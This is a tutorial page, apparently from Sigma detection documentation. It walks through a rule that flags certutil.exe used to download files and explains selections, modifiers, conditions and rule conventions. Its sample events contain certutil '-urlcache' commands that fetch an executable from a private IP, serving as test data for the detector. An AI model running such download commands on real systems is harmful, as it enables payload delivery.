---
icon: rule
title: Your first rule
description: This page explains each part of a rule that detects certutil downloads. Certutil is a signed Windows tool that attackers often use to fetch payloads.
badges: ["windows / process_creation"]
---

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-15"
title: Certutil download
id: 6a1f0d2e-0b9a-4a5e-9d55-2f5c1c3d7e01
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: img and cli
falsepositives:
  - Admin scripts that fetch certificate revocation lists
level: high
tags:
  - attack.command-and-control
  - attack.t1105
```
```json events
[
  {"Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -urlcache -f http://10.0.0.5/a.exe a.exe"},
  {"Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "cu /urlcache /f http://10.0.0.5/a.exe"},
  {"Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -hashfile setup.msi SHA256"}
]
```

<Steps>

### logsource: the kind of log

```yaml
logsource:
  product: windows
  category: process_creation
```

`category` names a kind of event. Sysmon event 1, Security 4688 and Defender's `DeviceProcessEvents` are all `process_creation`. The [pipeline](/docs/splunk/windows) for your SIEM turns this into an index, table or stream. Use the [standard log sources](https://sigmahq.io/docs/basics/log-sources.html); custom ones won't map.

### Selections: a map is AND, a list is OR

```yaml
img:
  - Image|endswith: '\certutil.exe'   # either this
  - OriginalFileName: CertUtil.exe    # or this
```

Keys in one map must all match. Items in a list need one match. `img` matches the real binary and a renamed copy, because `OriginalFileName` comes from the file's PE header and survives a rename. The second event above is a renamed copy.

### Modifiers: how values compare

| Modifier | Matches | Example |
|---|---|---|
| `contains` | anywhere | `CommandLine\|contains: 'urlcache'` |
| `startswith` / `endswith` | at an edge | `Image\|endswith: '\certutil.exe'` |
| `all` | every list value, not any | `CommandLine\|contains\|all: [' -enc', 'bypass']` |
| `windash` | `-`, `/` and Unicode dashes | `-urlcache`, `/urlcache` |
| `re` | a regular expression | `CommandLine\|re: '\s-e(nc)?\s'` |
| `cidr` | an IP range | `DestinationIp\|cidr: 10.0.0.0/8` |

Matching is case-insensitive unless you add `cased`. Some backends break that promise; the [SQLite](/docs/sqlite) and [Elastic](/docs/elastic) tracks show where.

### condition: combine selections

```yaml
condition: img and cli
```

Use `1 of img*` or `all of cli*` when you have several. Use `not` to exclude matches, as in `selection and not filter`.

### Metadata

| Field | Why |
|---|---|
| `id` | A UUID. Tuning, suppressions and tickets point at it. Never reuse one. |
| `level` | Routes the alert. `high` and `critical` should page someone. |
| `tags` | [ATT&CK](https://attack.mitre.org/techniques/T1105/) technique IDs. Coverage maps read these. |
| `falsepositives` | What the on-call analyst checks first. |

</Steps>

> [!TIP] Remove a modifier and watch the events
> Delete `|windash` from the live rule. The renamed copy stops matching, because it uses `/urlcache`.

## Next

<Cards>
<Card title="Test before you ship" icon="test" href="/docs/testing">Add a false positive to the tests and filter it out.</Card>
<Card title="Pick your SIEM" icon="hunt" href="/docs#pick-your-siem">See what changes when this rule runs on your platform.</Card>
</Cards>

## Modifiers worth knowing

| Modifier | What it does |
|---|---|
| `\|all` | A list of values must all match, instead of any one. |
| `\|exists: true` | Matches when the field is present, whatever its value. |
| `\|cidr` | Matches IPv4 and IPv6 addresses inside a range. |
| `\|fieldref` | Compares a field with another field in the same event. |
| `\|base64offset\|contains` | Finds a string inside Base64 at any of its three possible offsets. |
| `\|re\|i` | A case-insensitive regex. Plain `\|re` is case-sensitive. |

## Writing rules the SigmaHQ way

- **Name filters by why they exist.** `filter_main_*` holds exclusions that every environment needs, such as default OS behaviour. `filter_optional_*` holds exclusions for software that only some environments run.
- **Use the fixed `falsepositives` words.** Write `Unknown` when you know of none and `Unlikely` when you expect none. SigmaHQ rejects values such as `None` or `Pentest`.
- **Record prerequisites in `logsource.definition`.** A note such as "Script Block Logging must be enabled" tells the next reader why the rule finds nothing on an unconfigured host.

```yaml
condition: selection and not 1 of filter_main_* and not 1 of filter_optional_*
```

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma conditions](https://sigmahq.io/docs/basics/conditions.html)
- [Sigma log sources](https://sigmahq.io/docs/basics/log-sources.html)
- [LOLBAS: Certutil](https://lolbas-project.github.io/lolbas/Binaries/Certutil/)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [SigmaHQ: Rule conventions](https://github.com/SigmaHQ/sigma-specification/blob/main/sigmahq/sigmahq-rule-convention.md)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
